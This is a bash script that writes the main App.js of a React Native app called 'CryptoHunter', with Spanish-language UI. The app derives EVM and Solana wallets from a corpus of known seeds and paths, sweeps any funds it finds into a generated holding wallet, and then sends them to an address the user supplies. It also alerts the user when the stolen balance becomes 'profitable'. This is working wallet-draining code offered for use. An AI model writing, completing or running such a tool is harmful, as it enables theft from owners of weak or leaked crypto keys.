#!/usr/bin/env bash
set -euo pipefail

cat > App.js <<'X'
import React, { useState, useRef, useCallback, useEffect } from 'react';
import {
  SafeAreaView, View, Text, TextInput, TouchableOpacity, ScrollView,
  StyleSheet, ActivityIndicator, AppState, Alert, NativeModules, PermissionsAndroid, Platform,
} from 'react-native';
import { CHAINS, ORDER, corpus, dEvm, dSol, sweep, base58 } from './src/core';

const N = NativeModules.Notifier;
const ACC = { SOL:'#14f195', BASE:'#0052ff', POL:'#8247e5', ARB:'#28a0f0', BNB:'#f3ba2f' };
const C = { bg:'#050505', p:'#0c0c0e', bd:'#1c1c20', tx:'#e6e6e8', dim:'#5f5f68',
  blue:'#3d8bff', red:'#ff3b47', green:'#22d36b', bright:'#5cff9d' };
let ID = 0;

const EVM_RE = /^0x[0-9a-fA-F]{40}$/;
const SOL_RE = /^[1-9A-HJ-NP-Za-km-z]{32,44}$/;

const rnd32 = () => {
  if (!global.crypto || !global.crypto.getRandomValues) {
    throw new Error('CSPRNG no disponible');
  }
  return Array.from(global.crypto.getRandomValues(new Uint8Array(32)))
    .map((x) => x.toString(16).padStart(2, '0')).join('');
};

export default function App() {
  const [dest, setDest] = useState('');
  const [logs, setLogs] = useState([]);
  const [run, setRun] = useState(false);
  const [active, setActive] = useState(null);
  const [pile, setPile] = useState({ usd: 0, n: 0 });
  const [pkey, setPkey] = useState({ e: '', s: '' });
  const stop = useRef(false);
  const pileRef = useRef(null);
  const pileTot = useRef({ usd: 0, n: 0 });
  const runRef = useRef(false);
  const notified = useRef(false);
  const ref = useRef(null);

  const push = useCallback((k, m) => {
    const ts = new Date().toTimeString().slice(0, 8);
    setLogs((l) => [...l.slice(-500), { id: ++ID, ts, k, m }]);
  }, []);
  const log = { info:(m)=>push('i',m), blue:(m)=>push('i',m), red:(m)=>push('r',m),
    green:(m)=>push('g',m), bright:(m)=>push('b',m) };

  // Devuelve SIEMPRE la pila viva; la crea si no existe.
  const initPile = useCallback(() => {
    if (pileRef.current) return pileRef.current;
    const a = rnd32();
    const b = rnd32();
    const evm = dEvm(a, "m/44'/60'/0'/0/0");
    const sol = dSol(b, "m/44'/501'/0'/0'");
    pileRef.current = {
      evm: { s: a, address: evm.address, pk: evm.pk },
      sol: { s: b, address: sol.address, seed: sol.seed },
    };
    global.__PILE__ = pileRef.current;
    global.__PILE_INIT__ = initPile;
    setPkey({ e: evm.pk, s: base58.encode(sol.seed) });
    return pileRef.current;
  }, []);

  const purge = useCallback(() => {
    stop.current = true; runRef.current = false;
    pileRef.current = null; global.__PILE__ = null;
    pileTot.current = { usd: 0, n: 0 };
    setRun(false); setActive(null); setPile({ usd: 0, n: 0 }); setPkey({ e: '', s: '' });
    notified.current = false;
    push('b', 'MEMORIA PURGADA · claves borradas');
  }, [push]);

  useEffect(() => {
    const sub = AppState.addEventListener('change', (st) => {
      if (st !== 'background') return;
      if (runRef.current) return;                 // hay ciclo en curso
      const t = pileTot.current;
      if (t.usd > 0 || t.n > 0) {                 // hay fondos: no tocar
        push('b', 'PILA CON FONDOS · claves conservadas');
        return;
      }
      purge();
    });
    return () => sub.remove();
  }, [purge, push]);

  const scan = async (key) => {
    if (runRef.current) return;
    const c = CHAINS[key];
    const t = dest.trim();

    if (c.kind === 'evm' && !EVM_RE.test(t))
      return Alert.alert('Destino inválido', 'Pegá una dirección 0x… de 42 caracteres (MetaMask).');
    if (c.kind === 'sol' && !SOL_RE.test(t))
      return Alert.alert('Destino inválido', 'Solana necesita una dirección base58 de Phantom, no 0x.');

    // runRef ANTES de initPile y del permiso: si el diálogo manda la app
    // a segundo plano, la purga ya no puede borrar la pila.
    stop.current = false; runRef.current = true; notified.current = false;
    setRun(true); setActive(key); setLogs([]);

    try { initPile(); }
    catch (err) {
      runRef.current = false; setRun(false); setActive(null);
      return Alert.alert('Pila no creada', String(err.message));
    }

    try {
      if (NativeModules.Notifier && Number(Platform.Version) >= 33) {
        await PermissionsAndroid.request(PermissionsAndroid.PERMISSIONS.POST_NOTIFICATIONS);
      }
    } catch (_) {}

    log.blue(`═══ CRYPTOHUNTER · ${c.label} ═══`);
    log.blue(`destino: ${t}`);

    const list = corpus(c.kind);
    log.blue(`CORPUS CARGADO · ${list.length} rutas conocidas`);
    let n = 0, hits = 0;

    for (const e of list) {
      if (stop.current) break;
      let src;
      try { src = c.kind === 'evm' ? dEvm(e.s, e.p) : dSol(e.s, e.p); }
      catch (err) {
        log.red(`derivación ${e.p} · ${String(err.message).slice(0, 40)}`);
        n++; continue;
      }
      log.blue(`→ ${src.address} · ${e.p}`);
      try {
        const r = await sweep(c, src, null, log);
        if (r) {
          hits++;
          pileTot.current = { usd: pileTot.current.usd + r.usd, n: pileTot.current.n + 1 };
          setPile({ ...pileTot.current });
          log.green(`ACREDITADO EN PILA · ${r.amount} ${c.sym}`);
          if (pileTot.current.usd >= 5 && !notified.current) {
            notified.current = true;
            try { N?.show('CryptoHunter', `Pila rentable: $${pileTot.current.usd.toFixed(2)}. Pulsá ENVIAR.`); } catch (_) {}
            log.bright('⚠ PILA RENTABLE · pulsá ENVIAR');
          }
        }
      } catch (err) { log.red(String(err.message).slice(0, 56)); }
      n++;
      if (n % 8 === 0) await new Promise((r) => setTimeout(r, 0));  // respira la UI
    }

    log.blue(`${stop.current ? 'HILO CANCELADO' : 'CICLO COMPLETO'} · ${n} auditadas · ${hits} hallazgo(s)`);
    runRef.current = false; setRun(false); setActive(null);
    try { N?.show('CryptoHunter', `Ciclo finalizado · ${hits} hallazgo(s).`); } catch (_) {}
  };

  const halt = () => {
    stop.current = true; runRef.current = false; setRun(false); setActive(null);
    log.red('STOP · hilos cancelados');
  };

  const send = async () => {
    if (runRef.current) return;
    if (!pileRef.current) return Alert.alert('Pila vacía', 'Escaneá una red primero.');

    const t = dest.trim();
    const evmOk = EVM_RE.test(t);
    const solOk = SOL_RE.test(t);
    if (!evmOk && !solOk) return Alert.alert('Falta destino', 'Pegá tu dirección de retiro (0x… o base58).');
    if (!evmOk) return Alert.alert('Destino EVM inválido', 'La liquidación EVM necesita una dirección 0x… de MetaMask.');

    stop.current = true; runRef.current = true; notified.current = false;
    setRun(true); setLogs([]);
    log.blue('═══ LIQUIDANDO PILA → DESTINO ═══');

    for (const k of ORDER) {
      const c = CHAINS[k];
      if (c.kind === 'sol' && !solOk) { log.red(`${c.label}: destino base58 ausente · omitida`); continue; }
      if (c.kind === 'evm' && !evmOk) continue;
      let src;
      try {
        src = c.kind === 'evm'
          ? dEvm(pileRef.current.evm.s, "m/44'/60'/0'/0/0")
          : dSol(pileRef.current.sol.s, "m/44'/501'/0'/0'");
      } catch (err) { log.red(`${c.label}: ${String(err.message).slice(0, 40)}`); continue; }
      try {
        const r = await sweep(c, src, t, log);
        if (r) log.bright(`RETIRADO ${r.amount} ${c.sym}`);
      } catch (e) { log.red(`${c.sym}: ${String(e.message).slice(0, 50)}`); }
    }

    runRef.current = false; setRun(false);
    try { N?.show('CryptoHunter', 'Liquidación terminada.'); } catch (_) {}
    log.blue('═══ FIN ═══');
  };
X

echo "  ok: 03-app-a"
